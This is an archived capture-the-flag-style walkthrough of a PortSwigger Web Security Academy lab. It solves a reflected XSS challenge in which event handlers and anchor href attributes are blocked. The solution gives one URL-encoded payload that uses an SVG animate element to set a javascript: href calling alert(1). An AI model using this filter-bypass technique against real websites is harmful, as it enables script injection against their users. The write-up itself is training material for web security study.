# 14.27 Lab

- **Source URL:** https://cyberw1ng.medium.com/14-27-lab-reflected-xss-with-event-handlers-and-href-attributes-blocked-d2f9871fc8a8?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002834/https://cyberw1ng.medium.com/14-27-lab-reflected-xss-with-event-handlers-and-href-attributes-blocked-d2f9871fc8a8
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6761 (id 6761)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 14.27 Lab: Reflected XSS with event handlers and href attributes blocked

## This lab contains a [reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected) vulnerability with some whitelisted tags, but all events and anchor href attributes are blocked. To solve the lab, perform a [cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) attack that injects a vector that, when clicked, calls the alert function | Karthikeyan Nagaraj

# Description

This lab contains a [reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected) vulnerability with some whitelisted tags, but all events and anchor `href` attributes are blocked.

To solve the lab, perform a [cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) attack that injects a vector that, when clicked, calls the `alert` function.

Note that you need to label your vector with the word “Click” in order to induce the simulated lab user to click your vector. For example:

`<a href="">Click me</a>`

# Solution

1. Visit the following URL, replacing `YOUR-LAB-ID` with your lab ID:

`https://YOUR-LAB-ID.web-security-academy.net/?search=%3Csvg%3E%3Ca%3E%3Canimate+attributeName%3Dhref+values%3Djavascript%3Aalert(1)+%2F%3E%3Ctext+x%3D20+y%3D20%3EClick%20me%3C%2Ftext%3E%3C%2Fa%3E`
A YouTube Channel for Cybersecurity Lab’s Poc and Write-ups

Github for Resources:

Telegram Channel for Free Ethical Hacking Dumps

Thank you for Reading!

Happy Ethical Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
